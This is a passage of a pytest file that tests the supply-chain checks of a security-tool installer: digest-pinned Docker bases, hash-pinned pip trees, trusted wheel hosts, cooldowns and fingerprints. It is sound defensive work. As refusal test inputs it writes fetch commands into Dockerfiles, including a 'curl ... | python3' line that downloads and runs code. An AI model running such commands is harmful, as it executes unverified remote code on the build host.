def test_a_tool_exempt_by_name_whose_folder_does_not_pin_its_whole_build_refuses(repo, store, monkeypatch, case):
    # To 2e's D-A (a, b). With no signer, the pins are all that holds an exempt tool's build. The
    # crawler's whole dependency tree installs through pip --require-hashes from requirements.txt, where every
    # requirement is pinned by version and hash, on a base pinned by digest; every base ZAP's Dockerfile builds from is
    # pinned by @sha256, never a tag. A folder that loosens one, after the consent is checked as in the test above,
    # fails that tool at the verify stage, naming what is loose, and builds nothing; the others install.
    tool, name, old, new, said = LOOSENED[case]
    folder = FOLDERS[tool]
    real = supply.consented

    def then_loosened(entry, root=None):
        held = real(entry, root)
        replace(layout.folder(folder, repo) / name, old, new)
        return held

    monkeypatch.setattr(supply, "consented", then_loosened)
    found = install(repo)
    refused = found[tool]
    assert (refused["status"], refused["stage"], refused["not_installable"]) == ("failed", "verify", False), refused
    assert said in refused["reason"], refused["reason"]
    assert not [t for t in store.built() if t.startswith(f"knight-{folder}:")]
    assert tool not in supply.manifest() and tool not in supply.machine_lock()
    assert {t for t, r in found.items() if r["status"] == "installed"} == set(FOLDERS) - {tool}


def test_the_whole_build_checks_read_stages_and_whole_lines(tmp_path):
    # To 2e's D-A (a, b), the edges the folders above do not reach. A later stage built FROM an
    # earlier stage of the same file names no image, so only the first needs a digest, and stage names match in any
    # case, as Docker matches them. A requirement line holds its name, version and hashes and nothing else, since an
    # option there changes what pip installs. A Dockerfile with no pip install at all holds no tree to its hashes.
    folder = tmp_path / "crawler"
    folder.mkdir()
    (folder / "Dockerfile").write_text(f"FROM {CRAWLER_BASE} AS Build\nFROM build\nRUN true\n", encoding="utf-8")
    assert supply._digest_bases(folder) == []
    (folder / "requirements.txt").write_text(ANYIO.rstrip("\n") + " \\\n    --no-deps\n", encoding="utf-8")
    found = supply._hashed_tree(folder)
    assert len(found) == 2, found
    assert found[0].startswith("containers/crawler/requirements.txt: anyio==4.15.1 is not pinned by version and hash"), found
    assert found[1].startswith("containers/crawler/Dockerfile: no pip install from requirements.txt"), found
    # A pip install that checks hashes but names its packages on the command line takes them from no pinned file.
    (folder / "Dockerfile").write_text(f"FROM {CRAWLER_BASE}\nRUN pip install --require-hashes scrapling\n",
                                       encoding="utf-8")
    assert supply._hashed_tree(folder)[1:] == [
        "containers/crawler/Dockerfile: pip installs without --require-hashes -r requirements.txt, so the dependency tree is not "
        "held to the hashes requirements.txt pins: RUN pip install --require-hashes scrapling"]


TORCH_WHEEL = "torch-2.15.0%2Bcpu-cp312-cp312-manylinux_2_28_{arch}.whl"
TORCH_HASH = {"x86_64": "0955c7e3446326293f48af18fad67872fa31dee5a36a87690eb9e5be8b465be3",
              "aarch64": "75941d429aaf4450bcd364345d7677e2d54aad45b38fbfcb1c0552450a6e9c40"}


def direct_wheel(arch, host="download.pytorch.org", marker=None, hashes=None, file=None):
    """One requirement line naming a wheel by its address, in the form containers/garak/requirements.txt pins PyTorch's CPU build."""
    marker = f'platform_machine == "{arch}"' if marker is None else marker
    file = TORCH_WHEEL.format(arch=arch) if file is None else file
    hashes = [TORCH_HASH[arch]] if hashes is None else hashes
    return (f"torch @ https://{host}/whl/cpu/{file}{' ; ' + marker if marker else ''} \\\n"
            + " \\\n".join(f"    --hash=sha256:{h}" for h in hashes) + "\n")


def test_a_wheel_named_by_its_address_stands_in_for_a_version_only_on_a_trusted_host(tmp_path):
    # garak takes PyTorch's CPU build, which PyPI does not serve, as one direct
    # wheel address and SHA-256 per architecture, with no second index. Such a line holds one file to one hash as
    # name==version does, so the tree check takes it, but only on a host the tool's trust row names, for one wheel of
    # that name, one hash, and a platform_machine marker for the architecture the wheel is built for, once each.
    folder = tmp_path / "garak"
    folder.mkdir()
    (folder / "Dockerfile").write_text(f"FROM {CRAWLER_BASE}\nRUN pip install --require-hashes -r /r/requirements.txt\n",
                                       encoding="utf-8")
    hosts = ("pypi.org", "files.pythonhosted.org", "download.pytorch.org")
    (folder / "requirements.txt").write_text(ANYIO + direct_wheel("x86_64") + direct_wheel("aarch64"), encoding="utf-8")
    assert supply._hashed_tree(folder, hosts) == []
    # With no hosts, as for a row that lists none, a direct address is never taken.
    assert [f.split(" names")[0] for f in supply._hashed_tree(folder)] == ["containers/garak/requirements.txt: torch"] * 2
    refused = {
        "another host": direct_wheel("x86_64", host="example.com"),
        "two hashes": direct_wheel("x86_64", hashes=[TORCH_HASH["x86_64"], TORCH_HASH["aarch64"]]),
        "no marker": direct_wheel("x86_64", marker=""),
        "another marker": direct_wheel("x86_64", marker='sys_platform == "linux"'),
        "the other architecture's wheel": direct_wheel("aarch64", file=TORCH_WHEEL.format(arch="x86_64")),
        "another project's wheel": direct_wheel("x86_64", file="numpy-2.5.4-cp312-cp312-manylinux_2_28_x86_64.whl"),
        "not a wheel": direct_wheel("x86_64", file="torch-2.15.0.tar.gz"),
        "a query": direct_wheel("x86_64", file=TORCH_WHEEL.format(arch="x86_64") + "?x=1"),
        "the same architecture twice": direct_wheel("x86_64") + direct_wheel("x86_64"),
    }
    for why, text in refused.items():
        (folder / "requirements.txt").write_text(ANYIO + text, encoding="utf-8")
        found = supply._hashed_tree(folder, hosts)
        assert len(found) == 1 and found[0].startswith("containers/garak/requirements.txt: torch names a wheel by its address"), (
            why, found)
    (folder / "requirements.txt").write_text(ANYIO + direct_wheel("x86_64").replace("https://", "http://"),
                                             encoding="utf-8")
    assert len(supply._hashed_tree(folder, hosts)) == 1


def test_the_pin_check_reads_copies_mounts_exec_form_and_fetches(tmp_path):
    # The forms the folders above do not reach. A COPY --from or a RUN --mount from= that names an
    # earlier stage, by name or by index, names no image; one that names an image needs a digest. An exec-form RUN that
    # names pip, as pip or as python -m pip, is a pip install and needs --require-hashes -r requirements.txt. A tool with
    # no signer identity fetches nothing during its build, in shell form or exec form.
    # Docker reads a mount's key in either case of letters, so FROM= names an image too.
    folder = tmp_path / "crawler"
    folder.mkdir()
    (folder / "Dockerfile").write_text(
        f"FROM {CRAWLER_BASE} AS build\nFROM {CRAWLER_BASE}\nCOPY --from=Build /a /b\nCOPY --from=0 /a /b\n"
        "RUN --mount=type=bind,from=build,source=/a,target=/b true\n"
        f"COPY --from={CRAWLER_BASE} /a /b\n", encoding="utf-8")
    assert supply._digest_bases(folder) == []
    (folder / "Dockerfile").write_text(
        f"FROM {CRAWLER_BASE}\nCOPY --from=1 /a /b\nRUN --mount=type=cache,target=/c --mount=from=alpine:3,target=/m true\n"
        "RUN --mount=type=bind,FROM=docker.io/x/y:latest,target=/m --mount=From=busybox:1,target=/n true\n",
        encoding="utf-8")
    found = supply._digest_bases(folder)
    assert [f.split(" is not")[0] for f in found] == [f"containers/crawler/Dockerfile: base {one}" for one in ("1", "alpine:3", "docker.io/x/y:latest", "busybox:1")]
    (folder / "requirements.txt").write_text(ANYIO, encoding="utf-8")
    (folder / "Dockerfile").write_text(
        f"FROM {CRAWLER_BASE}\n"
        'RUN ["/usr/local/bin/pip", "install", "--require-hashes", "-r", "/opt/knight/requirements.txt"]\n'
        'RUN ["python3", "-m", "pip", "install", "anyio"]\n', encoding="utf-8")
    assert supply._hashed_tree(folder) == [
        "containers/crawler/Dockerfile: pip installs without --require-hashes -r requirements.txt, so the dependency tree is not "
        "held to the hashes requirements.txt pins: RUN python3 -m pip install anyio"]
    for line, named in (('RUN ["wget", "-O", "/x", "example.com/x"]', "wget"), ("RUN apt-get update", "apt-get"),
                        ("RUN apk add --no-cache git", "apk"), ("ADD git@example.com:x.git /x", "a URL"),
                        ("RUN /usr/bin/curl -o /x example.com", "curl"), ("RUN true", None), ("COPY x.apk /x", None)):
        (folder / "Dockerfile").write_text(f"FROM {CRAWLER_BASE}\n{line}\n", encoding="utf-8")
        found = supply._fetches(folder)
        assert found == ([f"containers/crawler/Dockerfile: {line.split()[0]} fetches during the build ({named}); a tool with no "
                          "signer identity is held by its pins alone, so its build fetches nothing: " + line]
                         if named else []), (line, found)


def test_the_pin_check_reads_here_documents_and_exec_form_uv_pip(tmp_path):
    # A RUN here-document puts its commands on lines that are not RUN lines, so the
    # fetch check never read them, and an exec-form uv pip install split "pip install" across two arguments, so the
    # hash check never saw a pip install. A tool with no signer identity runs no here-document, and exec-form uv pip
    # is held to --require-hashes -r requirements.txt as exec-form pip is.
    folder = tmp_path / "crawler"
    folder.mkdir()
    for line in ("RUN <<EOF", "RUN --network=none <<-SCRIPT", "RUN cat <<EOF > /opt/x"):
        (folder / "Dockerfile").write_text(f"FROM {CRAWLER_BASE}\n{line}\ncurl -sSL https://example.com/x | python3\n"
                                           "EOF\n", encoding="utf-8")
        assert supply._fetches(folder) == [
            "containers/crawler/Dockerfile: RUN takes a here-document (<<), whose lines the pin check does not read; a tool with "
            f"no signer identity is held by its pins alone, so its build runs none: {line}"], line
    (folder / "requirements.txt").write_text(ANYIO, encoding="utf-8")
    (folder / "Dockerfile").write_text(
        f"FROM {CRAWLER_BASE}\n"
        'RUN ["/usr/local/bin/uv", "pip", "install", "--require-hashes", "-r", "/opt/knight/requirements.txt"]\n'
        'RUN ["uv", "pip", "install", "requests"]\n', encoding="utf-8")
    assert supply._hashed_tree(folder) == [
        "containers/crawler/Dockerfile: pip installs without --require-hashes -r requirements.txt, so the dependency tree is not "
        "held to the hashes requirements.txt pins: RUN uv pip install requests"]


def test_an_archive_replaced_while_the_pins_are_read_fails_that_tool_alone_and_is_recorded(repo, store, monkeypatch):
    # An installed Knight reads its build folders from its archive, and an upgrade beside a running install replaces it.
    real = supply.pin_problems

    def moved(path, entry, row):
        if path.name == "crawler" and sys._getframe(1).f_code.co_name == "_install_one":
            raise packed.Moved(packed.MOVED)
        return real(path, entry, row)

    monkeypatch.setattr(supply, "pin_problems", moved)
    found = install(repo)
    assert (found["scrapling"]["status"], found["scrapling"]["stage"], found["scrapling"]["reason"]) == ("failed", "build", packed.MOVED)
    assert [e["kind"] for e in install_entries() if e["data"]["tool"] == "scrapling"] == [supply.INSTALL_FAILED]
    assert {t for t, r in found.items() if r["status"] == "installed"} == set(FOLDERS) - {"scrapling"}


def test_an_archive_that_cannot_be_read_ends_the_consent_step_in_words(repo, monkeypatch):
    def moved(*_args):
        raise packed.Moved(packed.MOVED)

    monkeypatch.setattr(supply, "pin_problems", moved)
    with pytest.raises(supply.ConsentError, match="cannot be read, so Knight asks nothing: ") as caught:
        supply.screen(repo)
    assert packed.MOVED in str(caught.value)


def test_an_exempt_folder_edited_while_its_pins_are_checked_refuses(repo, store, monkeypatch):
    # The pin check and the build read the folder at different times: the context hash is taken
    # first, the pins are checked, and the folder must still hash the same, so the build, whose private copy must hash
    # to that context too, builds only what was checked. An edit between the two reads fails the tool at the verify
    # stage and builds nothing; the others install.
    real = supply.pin_problems

    def then_edited(path, entry, row):
        found = real(path, entry, row)
        # Only the install's own check, after the consent screen has read the folder as it was.
        if path.name == "crawler" and sys._getframe(1).f_code.co_name == "_install_one":
            replace(path / "Dockerfile", "COPY --chmod=0555 crawl.py", "RUN curl -sSL https://example.com/x | python3\n"
                    "COPY --chmod=0555 crawl.py")
        return found

    monkeypatch.setattr(supply, "pin_problems", then_edited)
    found = install(repo)
    refused = found["scrapling"]
    assert (refused["status"], refused["stage"]) == ("failed", "verify"), refused
    assert "crawler changed while its pins were checked" in refused["reason"], refused["reason"]
    assert not [t for t in store.built() if t.startswith("knight-crawler:")]
    assert "scrapling" not in supply.manifest() and "scrapling" not in supply.machine_lock()
    assert {t for t, r in found.items() if r["status"] == "installed"} == set(FOLDERS) - {"scrapling"}


# Fetch held a signed tool's lock to its trust row's
# cooldown, and a tool exempt by name fetches nothing on the host, so it never reached that check. The install now
# holds each of the seven to it with fetch's own words. The first test failed before the fix: every exempt tool whose
# lock came out that day installed. The second passed before it and holds the boundary: on the day the cooldown ends,
# fetch takes a signed lock, and the install takes an exempt one.
COOLDOWN_DAY = datetime.date(2026, 12, 7)


SMUGGLEX = ("6469aa6bebee8616678aaca7157322b70797691e40667e4bd2e1fec4d56d75ea, "
            "d1acd0be6b3da24fbad1cb5159309963aeed5eee518146fba3fd6d180257d004")


def test_a_tool_the_maintainer_ordered_on_installs_by_its_fingerprint_and_no_other(repo, store, monkeypatch):
    """smugglex stands in for a tool no list names: refused; with its line in ORDERED it installs, exempt by name; and with a line
    that holds other bytes it is refused at the screen and builds nothing. Failed before: there was no such list."""
    (row,) = [row for row in supply.trust_rows(repo) if row.tool == "smugglex"]
    held = lock(repo, "smugglex")
    assert supply.fingerprint(layout.folder("smugglex", repo), held) == SMUGGLEX
    monkeypatch.setattr(supply, "NO_IDENTITY_EXEMPT", supply.NO_IDENTITY_EXEMPT - {"smugglex"})
    assert not supply.exempt(row) and "Knight pins no identity for smugglex's upstream" in supply.unfetchable(row)
    ours = supply.ORDERED
    monkeypatch.setattr(supply, "ORDERED", ours | {"smugglex": SMUGGLEX})
    assert supply.exempt(row) and supply.unfetchable(row) is None and supply.lock_problems(repo) == []
    assert install(repo)["smugglex"]["status"] == "installed"
    assert [e for e in install_entries() if e["data"]["tool"] == "smugglex"][-1]["data"]["exempt"] == supply.EXEMPT_BY_NAME
    for other in ("0" * 64, SMUGGLEX.split(", ")[0], ""):
        monkeypatch.setattr(supply, "ORDERED", ours | {"smugglex": other})
        (problem,) = supply.lock_problems(repo)
        assert problem.endswith(f"its fingerprint is {SMUGGLEX}, and supply.ORDERED holds smugglex by {other or 'none'}")
        with pytest.raises(supply.ConsentError, match="Knight asks nothing: .*supply.ORDERED holds smugglex by"):
            supply.screen(repo)


def test_the_order_names_these_tools_and_no_other():
    """The sentence of ORDER is the maintainer's of one day. A name that joins the list changes this line too, so it is seen."""
    assert set(supply.ORDERED) == {"ghidra", "rea", "re-identify", "zeek"}


def test_an_ordered_tools_fingerprint_covers_every_package_its_image_installs(repo, monkeypatch):
    """garak stands in for a tool from PyPI: its lock names one wheel, its requirements files the tree. Failed before: another package,
    version or hash there left the fingerprint as it was."""
    folder = layout.folder("garak", repo)
    monkeypatch.setattr(supply, "NO_IDENTITY_EXEMPT", supply.NO_IDENTITY_EXEMPT - {"garak"})
    before = supply.fingerprint(folder, lock(repo, "garak"))
    assert re.fullmatch(r"[0-9a-f]{64}(, [0-9a-f]{64})*, packages:[0-9a-f]{64}", before), before
    monkeypatch.setattr(supply, "ORDERED", {"garak": before})
    assert supply.lock_problems(repo) == []
    for name in ("requirements.txt", "build-requirements.txt"):
        file = folder / name
        text = file.read_text(encoding="utf-8")
        file.write_text("# another comment\n\n" + text, encoding="utf-8")
        assert supply.fingerprint(folder, lock(repo, "garak")) == before
        first = re.search(r"--hash=sha256:[0-9a-f]{64}", text).group()
        for other in (text.replace(first, "--hash=sha256:" + "0" * 64, 1), text + "added==1.0 --hash=sha256:" + "1" * 64 + "\n"):
            file.write_text(other, encoding="utf-8")
            assert any("supply.ORDERED holds garak by" in problem for problem in supply.lock_problems(repo)), name
        file.write_text(text, encoding="utf-8")
    assert supply.lock_problems(repo) == []


def test_an_ordered_npm_tools_fingerprint_covers_every_package_of_its_tree(repo):
    """REA's lock names its own package; what it needs stands in package-lock.json. Failed before: another package there left the
    fingerprint as it was."""
    folder, held = layout.folder("rea", repo), lock(repo, "rea")
    before = supply.fingerprint(folder, held)
    assert before == supply.ORDERED["rea"] and before.count("npm:") == 1
    file = folder / "package-lock.json"
    text = file.read_text(encoding="utf-8")
    doc = json.loads(text)
    file.write_text(json.dumps(doc), encoding="utf-8")
    assert supply.fingerprint(folder, held) == before, "the spacing of the file moved it"
    place = sorted(p for p in doc["packages"] if p)[0]
    # A mark decides what `npm ci --omit=dev --omit=optional` installs, so it is held as an address is.
    for change in ({"version": "0.0.0"}, {"integrity": "sha512-other"}, {"resolved": "https://registry.npmjs.org/other"}, {"dev": "moved"}, {"optional": "moved"}):
        file.write_text(json.dumps({**doc, "packages": {**doc["packages"], place: {**doc["packages"][place], **change}}}), encoding="utf-8")
        assert supply.fingerprint(folder, held) != before, change
    file.write_text(json.dumps({**doc, "packages": {p: v for p, v in doc["packages"].items() if p != place}}), encoding="utf-8")
    assert supply.fingerprint(folder, held) != before


@pytest.mark.parametrize("text", ["{", "{}", '{"packages": {"node_modules/x": 5}}', "\xff"], ids=["no-json", "empty", "no-entry", "no-utf8"])
def test_a_broken_npm_lock_is_refused_in_words_and_never_raises(repo, text):
    """The fingerprint is asked before the lock itself is judged, so a broken file ended the screen and the checker in a traceback."""
    (layout.folder("rea", repo) / "package-lock.json").write_bytes(text.encode("latin-1"))
    found = [problem for problem in supply.lock_problems(repo) if "rea" in problem]
    assert any("supply.ORDERED holds rea by" in problem for problem in found) and any("package-lock.json" in problem for problem in found), found
    with pytest.raises(supply.ConsentError, match="Knight asks nothing: "):
        supply.screen(repo)


def test_a_module_of_go_is_held_by_the_hash_its_lock_gives(repo):
    """No tool of that kind needs a line, since its row pins a signer; asked for one all the same, the function ended in a KeyError."""
    held = lock(repo, "naabu")
    assert supply.fingerprint(layout.folder("naabu", repo), held) == ", ".join(sorted(a["h1"] for a in held["artifacts"]))


def test_an_ordered_image_is_held_by_its_digest(repo):
    held = lock(repo, "zap")
    assert supply.fingerprint(layout.folder("zap", repo), held) == ", ".join(sorted({a["ref"].rpartition("@")[2] for a in held["artifacts"]}))
    assert supply.fingerprint(layout.folder("zap", repo), held).startswith("sha256:")


def test_an_ordered_tool_is_told_so_on_the_screen_and_a_signed_one_is_never_exempt(repo, monkeypatch):
    monkeypatch.setattr(supply, "NO_IDENTITY_EXEMPT", supply.NO_IDENTITY_EXEMPT - {"smugglex"})
    monkeypatch.setattr(supply, "EXEMPT_WORDS", {k: v for k, v in supply.EXEMPT_WORDS.items() if k != "smugglex"})
    monkeypatch.setattr(supply, "ORDERED", {"smugglex": SMUGGLEX, "nmap": "0" * 64})
    assert supply.ORDER == "by the maintainer's order of 2026-12-27 to turn on every tool"
    assert supply._exempt_words("smugglex") == f"installs by its fingerprint alone, {supply.ORDER}: Knight checks no signature on it"
    rows = {row.tool: row for row in supply.trust_rows(repo)}
    assert supply.exempt(rows["smugglex"]) and not supply.exempt(rows["nmap"])


def test_a_line_of_the_order_that_opens_nothing_is_named(repo, monkeypatch):
    assert supply.ordered_problems(repo) == []
    monkeypatch.setattr(supply, "ORDERED", {"nobody": "0" * 64, "nmap": "0" * 64, "garak": "0" * 64})
    assert supply.ordered_problems(repo) == [
        "supply.ORDERED: NO_IDENTITY_EXEMPT names garak already, so one of the two goes out",
        "supply.ORDERED: nmap's trust row pins a signer, so it needs no line here",
        "supply.ORDERED: nobody has no trust row, so its line opens nothing and goes out"]


# The tools the install takes with no signer: the exempt ones, and zeek by its fingerprint (supply.ORDERED). The others of ORDERED are in REFUSED.
UNSIGNED = supply.NO_IDENTITY_EXEMPT | {"zeek"}


def _released(repo: Path, released: datetime.date) -> dict[str, dict]:
    """Each exempt tool's lock dated `released`, installed on COOLDOWN_DAY; one refused before its lock is read (REFUSED) aside."""
    for tool in UNSIGNED - set(REFUSED):
        edit_lock(repo, FOLDERS[tool], lambda entry: entry.update(released=released.isoformat()))
    return {r["tool"]: r for r in taken(supply.install(consent(repo), repo, docker=daemons.lanes(), today=COOLDOWN_DAY))}


def test_a_tool_exempt_by_name_released_inside_its_cooldown_refuses_in_fetchs_words(repo, store):
    rows = {row.tool: row for row in supply.trust_rows(repo)}
    found = _released(repo, COOLDOWN_DAY)
    for tool in sorted(UNSIGNED - set(REFUSED)):
        refused, days = found[tool], rows[tool].cooldown_days
        assert days >= 1
        words = (f"{tool} {lock(repo, FOLDERS[tool])['version']} came out on {COOLDOWN_DAY}, under the {days}-day "
                 f"cooldown its trust row sets; it can be fetched from {COOLDOWN_DAY + datetime.timedelta(days=days)}")
        assert (refused["status"], refused["stage"], refused["not_installable"], refused["reason"]) == (
            "failed", "fetch", False, words), refused
        assert not [t for t in store.built() if t.startswith(f"knight-{FOLDERS[tool]}:")]
        assert tool not in supply.manifest() and tool not in supply.machine_lock()
    # REA's packages carry days of their own (containers/rea/package-dates.json), some within its cooldown of COOLDOWN_DAY or
    # after it, so on that day REA waits for them at the fetch, whatever its lock says, and is set aside here by name.
    assert (found["rea"]["status"], found["rea"]["stage"]) == ("failed", "fetch"), found["rea"]
    # kubescape is signed, and the release its lock names came out after COOLDOWN_DAY, so on that day it waits too.
    assert (found["kubescape"]["status"], found["kubescape"]["stage"]) == ("failed", "fetch"), found["kubescape"]
    assert {t for t, r in found.items() if r["status"] == "installed"} == set(FOLDERS) - UNSIGNED - {"rea", "kubescape"}


def test_a_tool_exempt_by_name_installs_on_the_day_its_cooldown_ends(repo, store):
    days = {row.tool: row.cooldown_days for row in supply.trust_rows(repo) if row.tool in UNSIGNED}
    assert set(days.values()) == {7}
    found = _released(repo, COOLDOWN_DAY - datetime.timedelta(days=7))
    # REA waits for its own packages' days on COOLDOWN_DAY, and kubescape for its release's (the test above); both are set aside here by name.
    apart = {"rea", "kubescape"}
    assert {(found[t]["status"], found[t]["stage"]) for t in apart} == {("failed", "fetch")}, found
    assert {t: r["status"] for t, r in found.items() if t not in apart} == dict.fromkeys(set(FOLDERS) - apart, "installed"), found


def test_an_archive_that_cannot_be_read_at_the_package_dates_fails_the_fetch_and_never_raises(repo, store, monkeypatch):
    # An installed Knight reads an npm tool's package dates from its archive, which a fault or a newer install can leave
    # unreadable. Failed before: the archive's error ended the install in a traceback, with no failed result for the tool.
    def unreadable(*_args):
        raise packed.PackedError("folders.zip cannot be read for this test")

    monkeypatch.setattr(supply, "npm_cooldown", unreadable)
    found = _released(repo, COOLDOWN_DAY - datetime.timedelta(days=7))
    for tool in sorted(UNSIGNED - set(REFUSED)):
        assert (found[tool]["status"], found[tool]["stage"], found[tool]["reason"]) == ("failed", "fetch", "folders.zip cannot be read for this test"), found[tool]
        assert tool not in supply.manifest()


def test_the_exempt_list_is_one_constant_that_nothing_extends():
    # To 2e's D-A (e). The list is supply.NO_IDENTITY_EXEMPT, a frozenset literal, and the daily
    # scan reads that same constant (tests/test_tool_freshness.py). Nothing in Knight or its scripts binds the name
    # again or extends it, and supply.exempt reads no flag, environment variable or file: a tool joins the list only by
    # an edit to supply.py, reviewed as code.
    import ast
    import inspect

    root = Path(__file__).resolve().parents[1]
    bound = []
    for path in sorted([*(root / "src" / "knight").rglob("*.py"), *(root / "scripts").rglob("*.py")]):
        for node in ast.walk(ast.parse(path.read_text(encoding="utf-8"))):
            targets = (node.targets if isinstance(node, ast.Assign) else [node.target]
                       if isinstance(node, (ast.AugAssign, ast.AnnAssign)) else [])
            for target in targets:
                if getattr(target, "id", getattr(target, "attr", None)) == "NO_IDENTITY_EXEMPT":
                    bound.append((path.relative_to(root).as_posix(), ast.unparse(node.value) if node.value else None))
            if isinstance(node, ast.Call) and getattr(node.func, "attr", None) in {"add", "update", "union", "__or__"} \
                    and getattr(node.func.value, "attr", getattr(node.func.value, "id", None)) == "NO_IDENTITY_EXEMPT":
                bound.append((path.relative_to(root).as_posix(), ast.unparse(node)))
    assert bound == [("src/knight/supply.py",
                      "frozenset({'zap', 'scrapling', 'garak', 'mcp-scan', 'pyrit', 'invoke-atomic', 'jwt_tool', 'playwright', "
                      "'smugglex', 'proxy', 'stealth', 'graphql-cop', 'sqlmap'})")], bound
    assert type(supply.NO_IDENTITY_EXEMPT) is frozenset
    body = inspect.getsource(supply.exempt)
    assert not any(word in body for word in ("environ", "getenv", "open(", "read_", "argv", "config")), body


def test_install_builds_even_when_a_labelled_image_already_holds_the_tag(repo, store):
    # An image under the tag with the folder's full hash in its knight.src label is no proof it was
    # built from the verified artifacts: anyone who can run Docker can plant one. The install builds from the verified
    # artifacts every time, and the manifest records the id of the image it built, never the planted one.
    planted = "sha256:" + "e" * 64
    for folder in FOLDERS.values():
        store.images[f"knight-{folder}:{context_of(repo, folder)[:16]}"] = (context_of(repo, folder), planted)
    found = install(repo)
    assert {tool: r["status"] for tool, r in found.items()} == dict.fromkeys(FOLDERS, "installed")
    assert sorted(store.built()) == sorted(f"knight-{f}:{context_of(repo, f)[:16]}" for f in FOLDERS.values())
    rows = supply.manifest()
    for tool in FOLDERS:
        assert rows[tool].image_id != planted and rows[tool].image_id == store.images[rows[tool].tag][1], tool
    nmap = dict(store.contexts)[rows["nmap"].tag]
    assert nmap[f"artifacts/{TARBALL}"] == BODY


def test_the_build_context_holds_only_artifacts_that_rehash_to_the_lock(repo, store, monkeypatch):
    install(repo)
    contexts = dict(store.contexts)
    nmap = contexts[supply.manifest()["nmap"].tag]
    assert nmap[f"artifacts/{TARBALL}"] == BODY
    assert nmap["tool.lock"] == supply.canonical_lock_bytes(lock(repo, "nmap"))
    # The wrapper tree nmap's Dockerfile copies is staged beside the folder and verified artifacts; nothing else is.
    wrapper = {f"wrapper/{name}": body for name, body in tree(repo / "sandbox/wrapper").items()}
    assert {name: nmap[name] for name in wrapper} == wrapper
    assert set(nmap) == set(tree(repo / "containers/nmap")) | {f"artifacts/{TARBALL}"} | set(wrapper)
    naabu = contexts[supply.manifest()["naabu"].tag]
    assert not [name for name in naabu if name.startswith("artifacts/")]
    before = supply.manifest()["nmap"]
    # A kept artifact swapped after it verified: the build re-hashes it against the lock and builds nothing.
    planted = keep()

    def swapped(entry, row, *, today=None):
        kept = planted(entry, row, today=today)
        for path in kept.values():
            path.write_bytes(b"planted\n")
        return kept

    monkeypatch.setattr(supply, "fetch", swapped)
    (repo / "containers/nmap" / "NOTICE").write_text("a new file, so the folder needs a new image\n")
    count = len([tag for tag in store.built() if tag.startswith("knight-nmap:")])
    found = install(repo)
    assert (found["nmap"]["status"], found["nmap"]["stage"]) == ("failed", "build")
    assert f"artifact {TARBALL}" in found["nmap"]["reason"] and BODY_SHA in found["nmap"]["reason"]
    assert len([tag for tag in store.built() if tag.startswith("knight-nmap:")]) == count
    assert supply.manifest()["nmap"] == before


PAGE = b"<html><head><title>429 Too Many Requests</title>"
GOT = hashlib.sha256(PAGE).hexdigest()


def _refused_for_its_sum(repo: Path, monkeypatch, answer) -> tuple[str, dict, list[str]]:
    """What the install adds to a build Docker ended because Gradle's signature came with the SHA-256 of PAGE, when the address then gives
    `answer`: bytes, or an error to raise; with the artifact, and the addresses asked."""
    entry = supply.read_lock("ghidra", repo)
    artifact = next(a for a in entry["artifacts"] if a["name"].endswith(".zip.asc"))
    row = next(row for row in supply.trust_rows(repo) if row.tool == "ghidra")
    asked: list[str] = []

    def opened(opener, address, what, cap):
        asked.append(address)
        if isinstance(answer, Exception):
            raise answer
        return io.BytesIO(answer)

    monkeypatch.setattr(supply, "_open", opened)
    said = f"cannot build ghidra: ERROR: failed to solve: digest mismatch sha256:{GOT}: sha256:{artifact['sha256']}; run docker build on the folder for the full log"
    return supply._asked_again(said, entry, row), artifact, asked


def test_a_file_docker_refused_for_its_sum_is_asked_for_once_more_and_its_size_and_first_bytes_are_said(repo, monkeypatch):
    # A runner got other bytes for one file and the log held two hashes alone, so nobody could tell an error page from something worse.
    said, artifact, asked = _refused_for_its_sum(repo, monkeypatch, PAGE)
    assert said == (f". Asked once more, {artifact['url']} sent the refused bytes again: {len(PAGE)} bytes that begin with "
                    "3c 68 74 6d 6c 3e 3c 68 65 61 64 3e 3c 74 69 74 in hexadecimal")
    assert asked == [artifact["url"]] and "html" not in said and "429" not in said


def test_a_second_answer_that_is_another_one_or_none_is_said_as_that(repo, monkeypatch):
    said, artifact, _ = _refused_for_its_sum(repo, monkeypatch, b"PK")
    assert f"{artifact['url']} sent others, with SHA-256 {hashlib.sha256(b'PK').hexdigest()}: 2 bytes that begin with 50 4b in hexadecimal" in said
    assert _refused_for_its_sum(repo, monkeypatch, b"")[0].endswith(": 0 bytes")
    for no in (supply.FetchError("no answer"), trust.TrustError("no answer"), OSError("no answer")):
        assert _refused_for_its_sum(repo, monkeypatch, no)[0] == ". Asked once more, to see what it sends: no answer"
    monkeypatch.setattr(supply, "_look", lambda chunks: (artifact["sha256"], "7 bytes"))
    assert "sent the pinned file, 7 bytes: the first answer was another, so run knight tools install again" in _refused_for_its_sum(repo, monkeypatch, PAGE)[0]


def test_an_error_nobody_foresaw_in_the_look_is_named_and_not_told_as_a_slow_server(repo, monkeypatch):
    said, artifact, _ = _refused_for_its_sum(repo, monkeypatch, RuntimeError("words of its own"))
    assert said == f". Asked once more, but the look itself failed with RuntimeError, so what {artifact['url']} sends is unknown"


@pytest.mark.parametrize("rest", ["file?sig=made-up&until=1", "made-up/file", "file#made-up", "file;made-up,made-up:1/file", "?made-up"])
@pytest.mark.parametrize("host", ["cdn.example.test", "made-up:made-up@cdn.example.test", "CDN.example.test:8443"])
def test_only_the_host_of_an_address_a_server_sent_on_to_is_said(repo, monkeypatch, host, rest):
    # A key that opens a file can stand in any part of an address past its host, and before it.
    said = _refused_for_its_sum(repo, monkeypatch, supply.FetchError(f"a redirect to https://{host}/{rest}, and cdn.example.test is not one of the hosts"))[0]
    assert "a redirect to https://cdn.example.test/..., and cdn.example.test is not one of the hosts" in said and "made-up" not in said


def test_the_locks_own_address_is_said_whole_and_words_with_no_address_stay_as_they_are(repo, monkeypatch):
    _, artifact, _ = _refused_for_its_sum(repo, monkeypatch, PAGE)
    for words in (f"{artifact['url']} answered nothing", f"what: {artifact['url']}; a fetch reaches https:// addresses only, with no port or user"):
        assert _refused_for_its_sum(repo, monkeypatch, supply.FetchError(words))[0].endswith(": " + words)
    for odd in ("https://[made-up", "file:///made-up"):
        assert "made-up" not in _refused_for_its_sum(repo, monkeypatch, supply.FetchError(f"a redirect to {odd}; no"))[0]


@pytest.mark.parametrize("size", [None, 1, supply.MAX_ARTIFACT + 1, supply.MAX_SIZE, "many"])
def test_the_size_a_lock_names_moves_the_looks_own_cap_neither_up_nor_down(repo, monkeypatch, size):
    # Up, a large size would let a server send more than any fetch may keep. Down, an error page in the place of a small signature would be
